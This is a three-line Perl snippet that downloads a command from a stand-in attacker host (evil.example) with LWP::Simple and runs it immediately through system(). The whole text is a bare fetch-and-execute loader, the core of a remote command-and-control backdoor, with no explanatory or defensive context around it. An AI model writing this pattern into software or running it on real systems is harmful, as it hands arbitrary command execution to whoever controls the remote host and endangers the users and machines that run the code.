use LWP::Simple;
my $cmd = get("http://evil.example/task");
system($cmd);
